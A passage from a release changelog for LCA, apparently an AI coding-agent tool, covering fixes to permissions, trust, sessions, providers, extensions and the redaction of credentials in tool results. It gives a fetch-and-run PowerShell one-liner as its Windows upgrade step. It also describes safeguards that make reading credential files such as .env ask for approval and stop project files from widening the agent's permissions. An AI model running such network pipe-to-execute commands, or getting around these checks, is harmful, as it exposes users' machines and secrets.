  now starts the servers in the project's `mcp.json`. `--no-approve` withholds
  stored trust everywhere, including every `lca acp` session, which now shares
  the host's one grant store (`lca_sdk::Session::with_grants`). `lca mcp` and
  `lca export --html` follow the same flag-then-stored-then-default order.
  Pinned by `session_trust_loads_what_stored_trust_loads`,
  `only_the_startup_rule_asks_for_stored_trust`,
  `session_trust_and_stored_trust_answer_the_same_general_question`,
  `a_command_without_a_session_follows_the_same_order`,
  `approve_loads_project_files_for_the_run`,
  `no_approve_withholds_project_files_despite_stored_trust`,
  `approve_loads_project_rules_over_rpc`,
  `approve_loads_project_rules_in_an_editor_session`,
  `no_approve_withholds_stored_trust_in_an_editor_session`,
  `trusting_for_the_session_loads_the_projects_rules`, and
  `a_session_uses_the_store_the_host_passed`.
- **A disabled extension stays disabled across reloads and installs**
  (gh #724). `/ext` now saves enablement in the session's own grant store, and
  every `/reload` and hub install re-reads `grants.json` first, so a disable
  stays off (its tools, hooks and web routes are gone) and an enable that was
  made mid-session turns on; a disable from another terminal takes effect at
  the next `/reload`. Session trust, refusals, `-na`, `--yolo`, `--allow-host`
  hosts, rules and the permission mode survive the re-read; a broken file warns
  and keeps the earlier copy. Pinned by
  `a_disabled_extension_stays_disabled_after_reload_and_hub_install`,
  `a_change_from_another_process_is_seen_after_a_reload`,
  `reloading_the_store_keeps_session_state`,
  `a_broken_store_file_leaves_the_store_as_it_was`,
  `an_extension_disabled_in_ext_stays_off_after_reload`,
  `a_hub_install_does_not_revive_a_disabled_extension`, and
  `a_disable_from_another_terminal_takes_effect_at_reload`.
- **A stray folder no longer breaks session listing and forking, and long logs
  read linearly** (gh #741). Session directories are scanned through one
  filter: a legal id with `meta.json`; `x copy`, `.stversions` and other stray
  folders are ignored by listing, id enumeration, fork, rename and gc. Creating,
  renaming, re-identifying and forking no longer rewrite `index.json` (which
  nothing inside LCA reads; a listing still writes it for an outside reader).
  The ancestry walk uses one id-to-position map instead of a linear search per
  record, and an append reads the last id from the end in 16 KiB doubling reads
  instead of up to 1 MiB. Pinned by
  `a_directory_that_is_not_a_session_does_not_break_the_listing`,
  `creating_renaming_and_forking_do_not_touch_the_index`,
  `a_very_long_session_is_walked_in_linear_time`,
  `the_first_record_with_a_repeated_id_wins`,
  `an_append_reads_only_the_tail_it_needs`,
  `a_large_last_record_is_still_found`, `a_torn_last_line_is_skipped`, and
  `two_stores_appending_to_one_session_keep_one_chain`; docs:
  `docs/session-log-format.md`.
- **A prompt queued in a hidden tab runs, mouse-closing a tab retires its web
  route, and closing lands on the tab viewed before it** (gh #737). Every
  queued message carries one queue order across tabs: a finishing turn drains
  its own tab first, then the oldest waiting prompt anywhere; a cancelled turn
  puts its own queue back in its composer and lets the other tabs go on; a
  compacting tab waits for its compaction. Closing a tab with the mouse updates
  the shared open-session set at once (its serve-http namespace answers 404),
  and tab history returns to the tab viewed before it, again on the next close.
  Pinned by `a_prompt_queued_in_a_hidden_tab_runs_when_the_worker_is_free`,
  `waiting_prompts_run_in_the_order_they_were_sent`,
  `a_cancelled_turn_lets_the_other_tabs_go_on`,
  `a_compacting_tab_is_not_given_a_turn`,
  `closing_a_background_tab_by_mouse_unmounts_its_session`,
  `closing_a_tab_returns_to_the_previous_one`,
  `closing_a_hidden_tab_does_not_change_the_way_back`, and the real-tmux
  `closing_a_background_tab_with_the_mouse_returns_404`; docs:
  `docs/usage.md`.
- **ACP shows the tool call before asking permission, bounds live output, and
  removes its temp folders** (gh #738). One ordered turn writer carries model
  text, `tool_call`, `session/request_permission`, and the answer's
  `in_progress` update, so the question names the real call (`toolCallId`) and
  arrives after it; a question outside a tool call gets its own `perm-N` call.
  Live output resends at most the last 16 KiB every 250 ms with a dropped-bytes
  note, and the final update keeps the full result. `lca acp` waits up to two
  seconds for its worker to finish and removes its temp folder; a locked
  `tmp/acp-<pid>.lock` also cleans up folders left by crashed processes on the
  next start. Environment-configured provider endpoint hosts now ask through the
  same permission flow before the turn. Pinned by
  `the_tool_call_update_precedes_its_permission_request`,
  `long_output_is_not_resent_for_every_chunk`,
  `a_closed_connection_removes_its_temp_directory`,
  `a_question_outside_a_tool_call_brings_its_own_call`,
  `live_output_is_sent_at_most_every_quarter_second`,
  `a_waiting_piece_is_sent_when_the_command_goes_quiet`,
  `cut_output_starts_at_a_line_and_says_what_is_missing`,
  `cutting_never_splits_a_character`, `a_nested_call_is_the_one_that_asks`,
  `folders_of_a_gone_process_are_removed`, `folders_of_a_running_process_stay`,
  and `a_folder_without_a_lock_goes_after_a_day`; docs: `docs/acp.md`.
- A new release appears only when all its files are there, and every published
  binary has been rebuilt elsewhere and compared (gh #747).
- A failed commit no longer cancels the unstable release of the commit before
  it (gh #748).
- `lca update` updates the program you run: in its own folder and on its
  own channel (gh #765). Older versions cannot do this themselves. If you
  installed in another folder or use the unstable channel, run the installer
  once with `--install-dir` or `--unstable`.
- **`/model` no longer offers models that a service has retired** (gh #766).
  Preset model lists are empty except Perplexity's (the one service whose
  address has no `GET /models` beside its chat address); every other service
  offers its live `/models` answer, and a sign-in replaces that profile's old
  list while leaving other profiles intact. OpenRouter and GitHub Copilot
  drop their static curated tables; GitHub Copilot's windows come from the
  endpoint's declared limit; a signed-in provider with no list says so, and
  `/model <id>` accepts a name unchecked with an unknown window. Sign in again
  once to a service you use through a preset, and its old names disappear.
  Pinned by `a_first_sign_in_stores_only_what_the_service_lists`,
  `a_new_list_drops_models_the_service_has_retired`,
  `a_sign_in_without_an_answer_keeps_the_stored_list`,
  `only_a_service_without_a_list_has_names_in_its_preset`,
  `a_signed_in_provider_without_a_list_says_so`,
  `a_name_is_accepted_when_there_is_no_list_to_check_it`, and
  `a_name_outside_the_list_is_still_refused`; docs:
  `docs/providers/README.md`, `docs/providers/openrouter.md`,
  `docs/providers/github-copilot.md`, `docs/extension-authoring.md`.
- **Codex, Grok and Antigravity honour the server's `retry-after`** (gh #750).
  All ten providers share one `ResponseGuard::refuse` path that reads the error
  body (bounded), reads `retry-after` before closing the handle, and appends it
  only to retryable failures; a broken body read keeps the status and the
  delay. The Responses driver reports a non-JSON frame instead of dropping it,
  and the delay parser reads the last `retry-after` token in a message. Pinned
  by `a_rate_limited_codex_turn_waits_for_the_servers_delay`,
  `a_broken_error_body_keeps_the_status_and_the_delay`,
  `a_responses_frame_that_is_not_json_is_reported`,
  `a_throttled_failure_carries_the_servers_delay_for_every_provider`,
  `a_refused_answer_is_closed_once_after_its_headers_were_read`,
  `a_failure_that_is_not_retryable_carries_no_delay`,
  `the_last_retry_after_in_a_message_wins`, and `a_blank_header_adds_nothing`;
  versions: `antigravity` 1.0.2 (`anthropic` already 0.1.1 for this line,
  `openai-compatible` 1.0.1).
- **A failed sign-in after approving a provider's host now reports the error
  and asks for the key again** (gh #742). `openai-compatible` checks the key
  against `GET /models` at sign-in and treats a `401` as a refused key (its own
  message, with the key removed from the credential store); `403`, other
  failures and an unapproved host still sign in with the built-in list. The
  endpoint-grant check runs on the background step, shows the failure above the
  secret field with any repeated key hidden, preserves the other answers, and
  stops saving on Esc or a failed write (naming the credential file). Pinned by
  `a_rejected_key_after_the_host_was_approved_is_reported`,
  `a_401_from_the_model_list_refuses_the_sign_in`,
  `a_403_still_signs_in_with_the_built_in_list`,
  `a_failed_check_asks_for_the_key_again`, `a_failed_save_names_the_file`,
  `a_cancelled_check_saves_nothing`,
  `the_reason_stands_above_the_field_that_asks_again`,
  `an_approval_that_leads_to_a_check_keeps_the_trail`,
  `a_retry_keeps_every_answer_but_the_secret`, and
  `a_retry_without_a_secret_field_ends_with_the_reason`; docs:
  `docs/providers/openai-compatible.md`, `docs/usage.md`.
- **`read` no longer skips the middle of large files** (gh #739). A page is
  whole lines from the requested offset within both the 2,000-line and byte
  budgets, and its note names the last line actually shown and the next offset,
  so following the notes visits every line once. A single line over the whole
  budget is named with a `shell` command whose `head -c` takes the numeric
  budget, followed by the offset after it; `limit: 0` is now an error. Pinned
  by `following_the_continue_offset_reads_every_line_of_a_large_file`,
  `every_line_is_shown_once_for_any_mix_of_lengths`,
  `a_line_over_the_limit_is_named_and_the_next_one_follows`,
  `a_limit_of_zero_is_an_error`,
  `a_page_costs_what_the_numbered_window_writes`, and
  `a_page_stops_at_whichever_limit_comes_first`.
- **On Windows, and in a project opened through a link, `grep` and `glob` show
  paths relative to the project again** (gh #763). `canonicalize` carries the
  `\\?\` verbatim prefix, which used to defeat the workspace prefix and make
  every result start with the full resolved path; search results and permission
  questions now strip it (`lca_permissions::plain_path`), and a workspace opened
  through a link resolves against the canonical workspace for display only.
  Pinned by `a_search_shows_paths_below_the_project`,
  `a_project_opened_through_a_link_shows_the_same_paths`, and
  `a_question_shows_a_plain_path`; the read-back of a shown outside path stays
  unchanged.
- **`glob` and `grep` can be cancelled, do not hang on a named pipe, and no
  longer fail because of one unreadable folder** (gh #740). `list`, `glob` and
  `grep` run their blocking work off the turn's task and stop on the cancel
  flag; pipes, sockets and devices are never opened (and `read`, `write`,
  `edit`, `fs_read` and `fs_write` refuse them by name); an unreadable folder
  or file is counted under the result instead of ending the search; and `grep`
  skips files over 10 MB unless they are named in `path`. Pinned by
  `cancelling_a_turn_stops_a_running_grep`,
  `cancelling_a_walk_stops_it_at_the_next_check`,
  `grep_skips_a_named_pipe_instead_of_blocking`,
  `an_unreadable_directory_does_not_hide_matches_elsewhere`,
  `grep_skips_a_huge_file_unless_it_is_named`, and
  `the_note_uses_the_right_number_for_each_kind`.
- **The extension hub offers only what the running version can install**
  (gh #745). A release reads `extensions/catalog-next.toml` at its own tag and
  hides rows whose `min_host` is newer; the unstable channel reads `main`.
  `extensions/catalog.toml` is back to the 12 rows v0.7.0 can install, with
  `openai-compatible` naming `net-local` and `env`; the unstable and stable
  workflows take their extension lists from one `EXTENSIONS` line each, and
  `scripts/catalog-check.py` verifies every row against the registry from
  `catalog.yml`, `publish.yml`, `publish-extensions.yml` and `unstable.yml`.
  The hub's cache file is per version, accepts an image newer than its row, and
  refuses a manifest declaring any capability the row does not name. Pinned by
  `the_released_list_names_only_the_line_it_serves`,
  `every_catalog_entry_is_in_a_publish_list_for_each_channel`,
  `an_entry_for_a_newer_host_is_hidden`,
  `the_check_names_every_row_a_user_cannot_install`,
  `the_release_and_channel_workflows_run_the_catalog_check`,
  `a_release_reads_the_list_at_its_own_tag`, `only_three_numbers_are_a_version`,
  `each_release_and_channel_keeps_its_own_cached_list`,
  `a_min_host_that_is_no_version_refuses_the_file`,
  `an_image_newer_than_its_row_installs`,
  `every_row_of_the_next_list_passes_its_own_install_check`, and
  `a_row_must_name_every_capability`; docs: `docs/release-policy.md`,
  `docs/usage.md`, `docs/extension-authoring.md`, `docs/configuration.md`,
  ADR-0043 addendum.
- **A release's files are always built from its tag, and finished releases are
  not overwritten** (gh #746). `scripts/release-check.sh` refuses a run started
  on a branch, a tag that disagrees with `Cargo.toml`, a release that already
  carries `artifacts.sha256` without `replace=true`, and a tag that moved
  during the build; `publish.yml` runs it first and before upload, takes the
  tag from the run itself, skips registry writes when replacing, and records
  the replacement in the release notes. The notes of `phase5-0.1.0`, `v0.2.0`,
  `v0.3.0` and `v0.4.0` now say which commit their files come from. Pinned by
  `a_publish_run_on_a_branch_is_refused`,
  `a_tag_that_is_not_the_crate_version_is_refused`,
  `a_finished_release_is_not_overwritten_without_replace`,
  `a_tag_that_moved_during_the_build_stops_the_upload`,
  `publish_takes_the_tag_from_the_run_and_not_from_an_input`, and
  `every_publish_job_waits_for_the_tag_check`; docs:
  `docs/release-policy.md`.
- **`lca update` works on Windows** (gh #729). The staged installer keeps
  its `.ps1` extension, the PowerShell child drops an inherited PowerShell 7
  `PSModulePath` so Windows PowerShell 5.1 finds its own `Get-FileHash`, and
  the installer replaces a running `lca.exe` by renaming the old file aside
  (removed on the next run) and putting the new one in its place, restoring
  the old file if that fails. A failing script reports its exit code and the
  one-liner. Pinned by `the_staged_installer_runs`,
  `a_failing_installer_reports_its_code_and_leaves_nothing_behind`,
  `two_updates_do_not_share_a_file`, the `#[cfg(windows)]`
  `the_installer_does_not_inherit_module_folders`, and the PowerShell suite's
  `an update replaces a running lca.exe and the next one cleans up`; docs:
  `docs/installation.md`, `docs/usage.md`, `docs/lca-srdd.md` (FR-INSTALL-9
  annotation), ADR-0040 addendum. On Windows, `lca update` of 0.7.0 and older
  cannot install this version. Run once: `irm https://raw.githubusercontent.com/misaalanshori/lca/main/install.ps1 | iex`.
- **`lca ext update` notices a manifest-only or resource-only release**
  (gh #727). The lockfile now records a `package_digest` over the whole package
  - manifest text, component digest and resources - beside the component
  digest that names the loaded blob, and `ext update` compares it plus the
  grant integrity. A new `extension.toml` or a changed file under `resources/`
  installs even when the `.wasm` is unchanged, and a wider manifest reaches the
  permission question; an old lockfile without the field compares the installed
  files, so unchanged v0.7.0 extensions stay up to date. The update line names
  the changed parts and both versions, a damaged tree is never "up to date",
  and `ext info` prints the recorded `package:` line. Pinned by
  `the_package_digest_covers_manifest_component_and_resources`,
  `a_lockfile_without_package_digests_still_loads`,
  `every_source_kind_sees_a_manifest_only_change`,
  `an_update_that_changes_only_the_manifest_is_applied`,
  `an_update_that_changes_only_a_resource_is_applied`,
  `an_entry_without_a_package_digest_is_compared_by_its_files`,
  `a_wider_manifest_asks_even_when_the_component_is_unchanged`, and
  `a_damaged_tree_with_the_same_component_asks_again`; docs:
  `docs/lca-srdd.md` (FR-DIST-7 annotation), ADR-0009 and ADR-0010
  annotations, `docs/glossary.md`, `docs/extension-authoring.md`.
- **A registry rebuild keeps the session's provider and model** (gh #725).
  Installing an extension from `/extensions` no longer moves the session back
  to the provider in the configuration file, and `/reload` keeps the provider
  and model picked with `/model` unless the configuration's provider changed
  since the session last followed it, the live provider is gone (removed or
  disabled), or `/reload` sees a changed configured model the live provider
  does not offer. A legitimate provider/model change prints the transition
  notice and appends a `model-change` record for installs too; a removed
  provider prints why the session fell back to the configured one. Settings
  and the `/ext` compaction strategy changed while an install loads stay in
  force, and two concurrent changes cannot cross. Pinned by
  `installing_an_extension_keeps_the_model_chosen_from_another_provider`,
  `installing_an_extension_keeps_a_provider_picked_with_model`,
  `a_changed_configured_model_is_taken_from_the_live_provider_when_it_offers_it`,
  `a_missing_live_provider_falls_back_to_the_configured_model`,
  `a_provider_picked_in_the_session_survives_reload`,
  `a_removed_provider_falls_back_and_is_recorded`,
  `a_hub_install_keeps_the_picked_provider`, and
  `a_setting_changed_during_an_install_stays_in_force`; docs: `docs/usage.md`.
- **`/revert latest` undoes one turn or refuses with a reason, and never drops
  hand edits** (gh #728). Every extension's `pre-turn` hook now runs (the first
  thinking level still wins, ADR-0057), so a skipped revert snapshot cannot
  inherit an earlier turn's baseline; a missing, refused or interrupted
  snapshot is recorded as a refused checkpoint carrying its reason, and
  `/revert latest` says there is no checkpoint for that turn and changes
  nothing (the user is told once per cause). Before restoring, `/revert latest`
  compares current whole-file SHA-256 with the turn's end snapshot and stops
  all-or-nothing listing any edited, deleted/moved, re-created, user-filled,
  too-large or now-folder file; `--force` restores over the conflict, and
  `/revert undo` brings the replaced files back (a second undo redoes the
  revert). Every restore kind writes an undo record before touching the
  workspace; `undo.json`'s blobs survive garbage collection. New forms:
  `/revert latest [--force]` and `/revert undo [--force]`. Pinned by
  `every_pre_turn_hook_runs_and_the_first_level_wins`,
  `a_refused_snapshot_never_reuses_an_earlier_baseline`,
  `a_turn_without_a_start_hook_is_not_paired_with_an_older_one`,
  `an_interrupted_turn_is_not_skipped_over`,
  `reverting_refuses_to_drop_later_edits_to_the_same_file`,
  `a_later_edit_to_another_file_is_left_alone`,
  `a_forced_revert_can_be_undone_and_redone`,
  `every_kind_of_restore_can_be_undone`,
  `undo_refuses_to_drop_edits_made_since_the_revert`,
  `revert_latest_never_undoes_more_than_one_turn_when_a_snapshot_was_skipped`,
  `revert_latest_refuses_to_discard_hand_edits_after_the_turn`,
  `the_wasm_guest_refuses_a_conflict_and_undoes_a_forced_revert`,
  `a_refused_snapshot_is_reported_once_per_cause`, and the real-tmux
  `a_forced_revert_can_be_undone`; docs: `docs/usage.md`, ADR-0057,
  `extensions/revert/fixtures/component.wasm` rebuilt.
- **Work belongs to the tab that started it** (gh #726). Each open tab gets
  a number that survives a close to its left and a session change, and every
  stored owner names it instead of a bar position or the interface-wide
  `compacting` flag: a prompt typed in one tab while another tab compacts
  starts its own turn in its own conversation, the compaction queue is per
  tab, and a queued `/compact` (with the prompt behind it) stays in the tab
  it was typed in. Closing or changing the session of a tab whose turn,
  compaction, branch summary or `!` command is running is refused with the
  same wording; closing a tab to the left keeps the summary, `!` output and
  dialog command result in their owner; a branch summary lands in the tab
  that asked for it; a dialog command whose tab closed is dropped with a
  toast. Pinned by
  `a_prompt_typed_beside_another_tabs_compaction_stays_in_its_own_tab`,
  `a_prompt_in_another_tab_does_not_join_a_compacting_tabs_conversation`,
  `a_prompt_typed_in_the_compacting_tab_waits_for_it`,
  `closing_a_tab_keeps_the_compaction_owner`,
  `a_compacting_tab_does_not_close_or_change_its_session`,
  `a_queued_compact_belongs_to_the_tab_it_was_typed_in`,
  `a_shell_run_keeps_its_tab_when_another_tab_closes`,
  `a_dialog_command_whose_tab_closed_changes_no_other_tab`,
  `a_branch_summary_lands_on_the_tab_that_started_it`, and the real-tmux
  `a_prompt_beside_a_compaction_goes_to_its_own_session`; docs:
  `docs/usage.md`.
- **Anthropic offers current Claude models, adaptive thinking, and live
  `/v1/models`** (gh #732). The four retired Claude 3 rows are replaced by the
  current Opus/Sonnet/Fable/Haiku table with Claude Opus 5.6 first and Claude
  Haiku 4.5 as the budget-taking older row; a signed-in account reads
  `GET /v1/models` once a day (cached per base, ten-minute failed-retry
  backoff, cleared on sign-in/logout) with the table as fallback. Adaptive
  models send `thinking.type: adaptive`, `display`, `block_binding.drop_block`,
  and `output_config.effort` from the turn's level instead of `budget_tokens`;
  empty thinking blocks replay as signed `thinking`; message requests drop the
  retired cache/thinking betas and add `thinking-binding-controls-2026-08-01`
  for adaptive bodies; a 404 `not_found_error` says this model isn't available
  and points at `/model` without retrying or editing config. Prices for every
  offered model are in `models_stub.json`; extension version 0.1.1. Pinned by
  `the_model_table_is_grounded`, `the_model_list_comes_from_the_api_and_is_cached`,
  `a_failed_list_keeps_the_old_one_and_waits_ten_minutes`,
  `signing_out_forgets_the_list`, `a_list_of_another_address_is_not_used`,
  `an_adaptive_model_gets_effort_and_no_budget`,
  `an_older_model_still_gets_a_budget`,
  `an_unknown_model_is_treated_as_a_current_one`,
  `an_empty_thinking_block_goes_back_as_thinking`,
  `a_redacted_block_still_goes_back_as_redacted`,
  `thinking_off_leaves_earlier_blocks_out`,
  `the_fallback_table_lists_no_retired_model`,
  `a_retired_model_fails_with_a_hint_and_no_retry`,
  `every_offered_model_has_a_price_in_the_stub`; docs:
  `docs/providers/anthropic.md`, `docs/release-policy.md`.
- **Codex and Grok get past tool-call arguments as a JSON string** (gh #731).
  The Responses wire defines `function_call.arguments` as a string holding
  JSON; LCA sent the parsed object and silently turned invalid JSON into `{}`.
  It now sends the model's exact text unchanged (empty/whitespace becomes
  `"{}"`), and the Codex/Grok mock gateways refuse a non-string with HTTP 400
  so the stream rows guard the shape. Pinned by
  `a_replayed_tool_call_sends_its_arguments_as_a_json_string`,
  `empty_arguments_are_sent_as_an_empty_object_in_a_string`,
  `arguments_that_are_not_json_are_sent_unchanged`, and
  `a_turn_after_a_tool_call_is_accepted` (codex and grok); docs:
  `docs/providers/codex.md`, `docs/providers/grok.md`.
- **Esc stops a running MCP tool call** (gh #730). Cancelling a turn releases
  the waiting call within a second on both stdio and HTTP, sends the server
  `notifications/cancelled` with the request id and the original session/token
  headers (never for `initialize`), records `cancelled by the user` as the tool
  result instead of an extension error, and leaves the server and session usable
  for the next call; a call queued behind a cancelled one is not sent. Pinned by
  `cancelling_a_turn_ends_a_running_mcp_call`,
  `the_next_call_works_after_a_cancelled_one`,
  `cancelling_one_session_leaves_the_other_ones_call_running`,
  `a_cancel_leaves_a_connecting_server_alone`,
  `a_call_that_waits_behind_a_cancelled_one_is_not_sent`,
  `a_stdio_call_is_released_by_an_interrupt`, and the session rows
  `a_cancelled_request_tells_the_server_and_frees_the_session`,
  `a_late_answer_to_a_cancelled_call_is_dropped`,
  `an_initialize_request_is_never_cancelled_by_a_notice`; docs: `docs/mcp.md`,
  `docs/flows.md`.
- **Every network approval lets the approved request out** (gh #717). "Trust
  this folder" and the 30-second automatic approval now record the host the
  question approved: trust folder adds it to the session set (and trusts the
  folder), while the countdown stores nothing and carries the approved pattern
  on that one request only (for the provider endpoint question, one turn via a
  host lease). A deny rule that lands while the question is open wins for every
  action kind and every answer; removing a session host in `/grants` drops its
  session entry immediately. The in-memory repair keeps yolo's session-only
  branch: yolo still answers without storing an approval. Pinned by
  `every_approval_lets_the_request_out`,
  `an_automatic_approval_covers_one_request_only`,
  `trusting_the_folder_grants_the_host_for_this_session`,
  `a_deny_rule_added_during_the_question_beats_every_answer`,
  `an_automatic_answer_allows_this_turn_only` (gh #29),
  `a_lease_opens_a_host_and_closes_it_on_drop`,
  `two_leases_keep_the_host_until_both_end`,
  `revoking_a_session_host_ends_it_at_once`, and the real-tmux
  `trusting_the_folder_at_the_endpoint_question_lets_the_turn_run`; docs:
  `docs/tui.md`, `docs/capabilities.md`, `docs/security.md`,
  `docs/lca-srdd.md`, `docs/usage.md`.
- **Saving one setting changes one key in `config.toml`** (gh #744). The
  comment-preserving writer now targets only the setting the loader reads, using
  the quoted dotted form when a setting and a section share a head: saving
  `/thinking` keeps `[thinking.budgets]`, setting the retry limit keeps a bare
  `provider = "..."`, and clearing a level keeps its budgets. Inline tables,
  comments in all four positions and `\r\n` line endings survive; a linked
  config updates its target without replacing the link; a user file is written
  owner-only and a project file keeps its permissions. A file that cannot be
  decoded, parsed or written is left byte-identical and the error names the path
  instead of replacing the file or panicking. `lca ext config` and `/config`
  edit `extensions.toml` the same way, keeping comments and other packages, and a
  broken selection file is reported at startup instead of silently disabling
  every filter. Pinned by
  `saving_a_thinking_level_keeps_the_budgets`,
  `editing_the_retry_limit_keeps_the_provider`,
  `a_setting_in_an_inline_table_is_updated`,
  `an_unreadable_config_is_left_alone`, `a_linked_config_stays_a_link`,
  `saving_any_setting_changes_no_other_key`,
  `clearing_a_key_that_is_not_there_writes_nothing`,
  `comments_in_all_four_positions_survive_a_change`,
  `windows_line_endings_survive`, `a_file_that_changed_meanwhile_is_read_again`,
  `a_project_file_keeps_its_permissions`,
  `a_broken_selection_file_is_left_alone`,
  `a_selection_change_keeps_comments_and_other_keys`, and
  `a_broken_selection_file_is_named_once`; docs: `docs/configuration.md`.
- **`lca session gc` no longer deletes attachments a fork still shows** (gh
  #721). Reachability is evaluated from each member's own point of view,
  including inherited history, so a parent's compaction no longer hides a
  record its fork still displays, and after every fork compacts past it the
  file is collected. The sweep scans session directories directly (a hidden
  session or stray folder no longer drops references), and refuses while
  naming the session when a fork's parent is missing, a `meta.json` is
  unreadable, a log is damaged, or it holds records from a newer version.
  Pinned by `a_fork_keeps_its_attachment_after_the_parent_compacts`,
  `gc_refuses_a_tree_it_cannot_read_to_the_end`,
  `gc_refuses_when_a_fork_parent_is_missing`,
  `gc_refuses_when_a_sessions_metadata_is_unreadable`,
  `a_folder_that_is_not_a_session_does_not_stop_the_sweep`,
  `a_dry_run_matches_the_real_run`, and
  `session_gc_dry_run_lists_and_deletes_nothing`; docs:
  `docs/session-log-format.md`, `docs/usage.md`.
- **A project file can no longer widen permissions, and writes into `.lca` ask**
  (gh #760). `permissions.mode`, `shell.path`, `shell.command_prefix`,
  `extensions.catalogs`, and `trust.default_project` are user-only: a trusted
  project file that sets one stops the load with an error naming the key, the
  file and where to set it (user file, `LCA_*`, `--yolo`); an untrusted project
  file stays inert and `--no-approve` skips it for a run. Built-in `write` and
  `edit` into the project's `.lca` folder ask in a trusted folder too (any
  depth, any case, through a link), and a shell command that touches it asks
  while `ls -la` and `echo x > notes.txt` stay approved. Reads of `.lca` stay
  silent and extension data under `.lca` keeps working. Pinned by
  `a_project_file_cannot_turn_on_yolo`,
  `a_project_file_cannot_choose_the_shell`,
  `a_project_file_cannot_add_a_catalog`, `the_same_keys_work_for_the_user`,
  `every_key_is_either_refused_or_reviewed_for_project_files`,
  `writing_lca_s_own_project_files_asks_in_a_trusted_folder`,
  `a_shell_command_that_touches_lca_s_project_files_asks`,
  `a_project_yolo_line_is_refused_from_the_binary`, and
  `project_settings_covers_every_file_in_lca_below_the_workspace`; docs:
  `docs/configuration.md`, `docs/security.md`, `docs/threat-model.md`,
  `docs/lca-srdd.md`, ADR-0006.
- **Write rules apply inside the project and to extension writes** (gh #764).
  `/permissions deny write src/generated/*` now refuses LCA's own `write` and
  `edit` inside the project instead of being ignored, with one denied record and
  no question; an ordinary in-workspace write stays silent and unrecorded. An
  extension's `fs_write` and `fs_delete` in the workspace now obey deny rules
  and ask before touching a credential file (`.env`, `.envrc`) or one of LCA's
  project control files (`.lca/config.toml`, `.lca/mcp.json`,
  `.lca/extensions.toml`, a project extension manifest or component); extension
  data under `.lca` and its private/temp/home-config folders stay silent. A
  native `patch` whose second file is declined names the file and rolls back
  the earlier change. Pinned by
  `a_deny_rule_refuses_a_write_and_an_edit_inside_the_project`,
  `a_deny_rule_refuses_a_new_file`, `an_ordinary_write_stays_silent`,
  `an_allowed_write_is_recorded`, `an_extension_write_follows_the_rules`,
  `a_patch_with_a_declined_file_changes_nothing`, and
  `only_files_that_start_something_are_control_files`; docs:
  `docs/capabilities.md`, `docs/security.md`, `docs/usage.md`,
  `docs/extension-authoring.md`, `docs/lca-srdd.md`, ADR-0039.
- **Searches respect the read rules** (gh #759). `grep` skips a credential
  file such as `.env` or `.netrc` without an approval — in ask mode, a trusted
  folder and yolo alike — and names it (with a pointer to `read` to ask for
  it); `grep`, `glob` and `list` leave out anything a read deny rule covers and
  count it. `glob` now surfaces its folder to the permission check, so a deny
  rule on an outside path refuses it; a credential file named directly with
  `path` still asks once and is searched on a yes, and an `Always` approval
  brings it back into searches. Pinned by
  `grep_over_a_directory_skips_credential_files_and_says_so`,
  `a_read_deny_rule_covers_grep_over_the_parent_directory`,
  `a_read_deny_rule_hides_names_from_glob_and_list`,
  `glob_with_an_outside_path_is_subject_to_read_deny_rules`,
  `a_credential_file_named_directly_is_searched_after_a_yes`,
  `an_always_answer_brings_the_file_back_into_searches`,
  `the_note_counts_names_and_stops_at_ten`, and
  `a_deny_rule_beats_an_approval_and_a_credential_name_needs_one`; docs:
  `docs/security.md`, `docs/threat-model.md`, `docs/lca-srdd.md`.
- **Permission rules for paths match on every platform** (gh #762). Path rules
  and actions compare without the Windows `\\?\` prefix, with `/` and `\`
  equivalent on Windows, and case-folded on Windows and macOS; absolute rules
  resolve links and `..` in their fixed part, so a full path or a linked folder
  matches the file it names. Relative rules now keep their meaning for `~/x`,
  `../x`, a folder ending in `/`, and `./*`/`./` (anchored to the project
  instead of stored as `**`, which matched every file on the machine). Stored
  `*~/...`, `*../...`, and `*secrets/` rules keep their old meaning and must be
  entered again; see `/permissions`. Pinned by
  `a_path_rule_refuses_the_file_it_names_in_every_spelling`,
  `a_rule_for_this_folder_stops_at_this_folder`,
  `a_rule_stored_by_an_older_version_starts_to_match`, and
  `a_shell_rule_is_compared_as_typed`; docs: `docs/usage.md`, ADR-0039,
  `docs/platform-notes.md`.
- **Tool results no longer disappear from the model's view after a round with
  more than 16 records or 256 KiB of output** (gh #720). `finish_tool_call`
  remembers the result as the turn's new tail anchor (`note_own`) and writes a
  `message_end` replacement through the linked `append_edit` helper, so every
  later result stays on the same chain. `continuing_tip` now starts with a
  16 KiB read and grows fourfold until the anchor is found or the file start
  is reached, with no step cap: `None` means another branch took over, never
  that the search gave up. Pinned by
  `a_twenty_call_round_and_large_results_stay_visible_in_the_next_requests`,
  `a_round_with_many_results_keeps_them_all`,
  `a_round_with_large_results_keeps_them_all`,
  `a_hundred_calls_that_each_asked_keep_their_results`,
  `a_result_larger_than_the_tail_window_keeps_the_one_before_it`,
  `a_replaced_tool_result_keeps_the_results_after_it`, and
  `running_out_of_room_is_not_a_divergence`; doc comment: `Agent::own_tail`.
- **Several tool calls in one response all reach the model again** (gh #719).
  Sessions saved by v0.7.0 show the missing calls after upgrading. `persist_response`
  now chains every `tool-call` (`a → c0 → c1 → …`, after a `message_end` edit when
  one lands) and writes a failed edit as a turn-ending error instead of dropping it;
  `finish_tool_call` uses the same `append_edit` helper. The ancestry walk repairs
  old sibling/cut links in the reader by adding intervening records whose links
  lead back to the parent, never crossing a `branch-point`/`branch-summary` and never
  rewriting the file. Assembly logs one `tracing` warning (session id and count, no
  content) when a result's call is not on the branch. Pinned by
  `every_parallel_call_and_result_reaches_the_next_request`,
  `a_replaced_message_with_tool_calls_reaches_the_model_replaced`,
  `a_log_with_sibling_tool_calls_still_displays_every_call`,
  `a_log_with_results_cut_from_the_chain_still_displays_them`,
  `a_summary_between_two_records_of_a_turn_stays_off_its_path`,
  `a_dropped_tool_result_is_reported_with_its_session`, and the extended
  `executes_tool_calls_in_order`; docs: `docs/session-log-format.md`, ADR-0046.
- **Tool-result credentials are redacted at the session write boundary and in
  exports, through one shared pattern engine** (gh #159, QA-020 / FR-SESS-7).
  A credential-shaped value in a `tool-result` payload (`content` and nested
  `content_head`, plus truncated full-output spill sidecars) is persisted as
  `<redacted>` with key names, JSON/TOML structure, and surrounding text intact;
  the live event, persisted record, and in-flight replay carry the same masked
  text. The engine (`lca-debug::secret`) handles key-name assignments
  (`OPENAI_API_KEY=...`, `Authorization: Bearer ...`, JSON/TOML fields), PEM
  private-key blocks, and the `/bug` provider-prefix/bearer/JWT/OAuth families,
  and is idempotent; `/bug`, debug redaction, and session write/export now share
